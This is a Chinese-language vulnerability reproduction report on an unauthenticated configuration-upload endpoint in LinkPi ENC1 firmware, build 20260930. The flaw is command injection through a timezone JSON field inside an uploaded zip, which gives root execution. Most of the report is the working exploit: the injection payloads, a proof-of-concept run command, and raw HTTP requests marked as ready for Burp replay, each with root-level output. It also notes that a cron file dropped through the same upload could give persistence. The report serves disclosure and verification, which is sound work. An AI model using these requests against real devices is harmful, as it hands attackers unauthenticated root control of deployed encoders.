# VULN-uploadconf-tzselect-rce —— LinkPi ENC1 20260930 `/link/upd/uploadConf.php` 未认证配置包上传 + `tzselect` 命令注入（root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC1（HI3520DV400，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:8f173edaae23126ea4aec72b9f55462f92427ef4f4e5827d5d1d2108e702548b`）
- 发现来源：本轮自审（`/link/webflex` 未 include `session.php` 的端点）
- 漏洞组件：`/link/webflex/link/upd/uploadConf.php`（无 `session.php`、无任何认证）
- 根因：把上传文件存为 `/link/update/configs.zip` 后 `exec("unzip -o ... -d /link/config/")`，
  再读 `/link/config/misc/timezone/tzselect.json` 的 `timeArea`/`timeCity` 直接拼进
  `exec("cp /link/config/misc/timezone/zoneinfo/".$area."/".$city." /etc/localtime")`（第 14 行）。
  上传包由攻击者控制 → 可写入自己的 `tzselect.json` → `timeArea` 里放 `;` 即 root 命令注入
  （php-fpm 以 `-R` 运行，worker `user=root`）。
- 触发：未认证 multipart `POST /link/upd/uploadConf.php`，`file=configs.zip`，zip 内
  `misc/timezone/tzselect.json = {"timeArea":"x; id > /link/config/rce_conf.txt; #","timeCity":"y"}`
- 可观察现象：
  - 对照 1：未认证 `GET /dashboard.php` → 302 `/login.php`（`session.php` 门存在）
  - 对照 2：触发前 `GET /config/rce_conf.txt` → 404
  - 触发：上传返回 `{"isSuccess":true}`
  - 读回：`GET /config/rce_conf.txt` → **200** `uid=0(root) gid=0(root) groups=0(root)`
  - 来源：容器内 `/proc/net/tcp`（第二次上传注入读出）`ESTABLISHED` `050011AC:0050 0141A8C0:...` →
    本地 172.17.0.5:80 ← 对端 **192.168.65.1**（非回环）
- 证据：`evidence/VULN-uploadconf-tzselect-rce.pcap`（76 帧）、`poc/VULN-uploadconf-tzselect-rce.py`、本报告
- 估计严重度：CWE-306 + CWE-78，CVSS 3.1 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 前置条件与边界

- 需要的配置：无（`/link/update` 0777、`/link/config` 0775，出厂即存在；busybox `unzip` 可用）。
- 触发条件：访问 Web 端口 80。
- 顺带影响（同一端点，未单独出条目）：
  - 未认证覆盖 `/link/config/` 下任意文件（zip 内容直接解到 `/link/config/`）；zip 内若含
    `auto/root.cron` 会被 `cp -a` 到 `/var/spool/cron/crontabs/root`（第 8–9 行）——容器内 crond 未启动，
    该持久化路径未实测。
  - busybox `unzip` 是否允许 `../` 越界未测（本次只用包内 `misc/timezone/tzselect.json` 正路径）。
- 不覆盖：其他 build、ENC1v2/ENC1v3。

## 3. 复现环境

- 固件/镜像同 `REPORT-CVE-2026-155911.md` §3：
  - 固件 zip sha256 `49da4ff840d53b0d387c6ef12e64fa16cca16b1b307d5b282749b4fe90cb0e90`；
    `rootfs.img` sha256 `b04bb2e636de9803542e8154d771b975e0bb29cf4d176fe4e6a5329519b48920`
  - 镜像 `linkpi-enc1:20260930`，digest `sha256:8f173edaae23126ea4aec72b9f55462f92427ef4f4e5827d5d1d2108e702548b`
  - `docker run -itdP` 只发布 80/tcp；nginx/1.22.1、PHP/8.0.28、php-fpm `-R`（root）
- 源码要点：`uploadConf.php` 第 4–14 行（move_uploaded_file → unzip → tzselect 拼接 exec）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc1_20260930 <image>
PORT=$(docker port linkpi_enc1_20260930 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-uploadconf-tzselect-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-uploadconf-tzselect-rce \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 发出的 6 个请求（均带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /config/rce_conf.txt` | 404（对照） |
| 3 | `POST /link/upd/uploadConf.php`（configs.zip，timeArea 写 `id > /link/config/rce_conf.txt`） | 200 `{"isSuccess":true}` |
| 4 | `GET /config/rce_conf.txt` | 200 `uid=0(root) gid=0(root) groups=0(root)` |
| 5 | `POST /link/upd/uploadConf.php`（configs.zip，timeArea 写 `/proc/net/tcp`） | 200 |
| 6 | `GET /config/rce_src.txt` | 200，`ESTABLISHED` 行 `050011AC:0050 0141A8C0:... 01` |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-36c58c5904c39b7da8c8e02c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=784b94e37cbd1de8a1fb062ffb5e6f6f; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/rce_conf.txt` → 404

```http
GET /config/rce_conf.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-36c58c5904c39b7da8c8e02c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：未认证 `POST /link/upd/uploadConf.php`（multipart，configs.zip 里 `misc/timezone/tzselect.json` 的 `timeArea` 注入）

```http
POST /link/upd/uploadConf.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 409
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulnacc10660c1cc4e089aa99eedd38ba6ed
X-Repro-Nonce: RV-36c58c5904c39b7da8c8e02c
Connection: close

<body 构造（multipart/form-data；各行为 CRLF 换行，<bnd> 即上面 Content-Type 里的 boundary 值）>
Content-Type: multipart/form-data; boundary=----vuln<bnd>

------vuln<bnd>
Content-Disposition: form-data; name="file"; filename="configs.zip"
Content-Type: application/zip

<configs.zip 内容（zipfile ZIP_DEFLATED）：唯一成员 misc/timezone/tzselect.json
  {"timeArea": "x; id > /link/config/rce_conf.txt; #", "timeCity": "y"}>
------vuln<bnd>--
（完整 409 字节原始 body 见 evidence/VULN-uploadconf-tzselect-rce.pcap；
 zip 由 poc 的 make_configs_zip() 生成）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"isSuccess":true}
```

### 第 4 步：读回：`GET /config/rce_conf.txt` → `uid=0(root)`

```http
GET /config/rce_conf.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-36c58c5904c39b7da8c8e02c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root)
```

### 第 5 步：来源：再上传一次（`timeArea` 写 `/proc/net/tcp` 到 `rce_src.txt`）

```http
POST /link/upd/uploadConf.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 425
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vuln43afd3853b65453f9b90a06389cd54a7
X-Repro-Nonce: RV-36c58c5904c39b7da8c8e02c
Connection: close

<body 构造（multipart/form-data）> —— 与上一步同结构，仅 timeArea 换成
  "x; cat /proc/net/tcp > /link/config/rce_src.txt; #"
（完整 425 字节原始 body 见抓包；zip 由 make_configs_zip() 生成）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"isSuccess":true}
```

### 第 6 步：读回：`GET /config/rce_src.txt`

```http
GET /config/rce_src.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-36c58c5904c39b7da8c8e02c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   7: 050011AC:0050 0141A8C0:C829 01 00000000:00000000 00:00000000 00000000     0        0 444604760 1 00000000b249f6d3 20 4 30 10 -1
  11: 0100007F:2328 0100007F:923E 01 00000000:00000008 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

### 5.1 PCAP

- `evidence/VULN-uploadconf-tzselect-rce.pcap`：**76 帧**；
  sha256 `1ea43fd067f4a2fe4fb0dbaf1fcdcfb640fb6483f7caf83cbf4c6c9d9f4f39a8`
- nonce：`RV-36c58c5904c39b7da8c8e02c`（MANIFEST 同名；PCAP 含 6 处 `X-Repro-Nonce` 头）
- 抓包：iface `lo0`，filter `tcp port 57052`
- 逐帧：请求 5/17/31/43/56/69，响应 7（302）/19（404）/33（200）/45（200，39B）/59（200）/71（200，2400B）；
  6 条 TCP 会话（12+12+14+12+14+12 = 76 帧）

### 5.2 关键响应

- 首次上传响应（PCAP 第 33 帧）：`{"isSuccess":true}`
- 读回（PCAP 第 45 帧，39 字节）：`uid=0(root) gid=0(root) groups=0(root)`
- 来源（PCAP 第 71 帧 `/proc/net/tcp`）：`050011AC:0050 0141A8C0:... 01` = 172.17.0.5:80 ← 192.168.65.1

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | `GET /config/rce_conf.txt` 触发前 | 404 | 404 |
| 触发 | 未认证上传含 tzselect.json 的 zip | 200 `isSuccess` | 200 `{"isSuccess":true}` |
| 读回 | `GET /config/rce_conf.txt` | 200 含 root id | 200 `uid=0(root) gid=0(root) groups=0(root)` |
| 来源 | 容器 `/proc/net/tcp` | `ESTABLISHED` 对端非回环 | 192.168.65.1（本地 172.17.0.5:80） |

## 7. 没测 / 未成功的部分（如实边界）

- 未测 zip 内 `../` 越界写（busybox unzip 的行为未验证）；未测 `auto/root.cron` 持久化（容器无 crond）。
- 未测其他 `upload*` 端点（`uploadRes` 另列条目；`uploadPatch` 未深入）。
- 宿主 pcap 两端为 127.0.0.1（Docker Desktop 端口转发）；容器侧来源由 `/proc/net/tcp` 读回证明。
- 该漏洞是本轮审计发现，与已交付的 CVE-2026-155911/155912 不同端点、不同根因，未提交 CVE 编号。

## 8. 参考

- 固件 `/link/webflex/link/upd/uploadConf.php`（20260930 rootfs 原始文件）
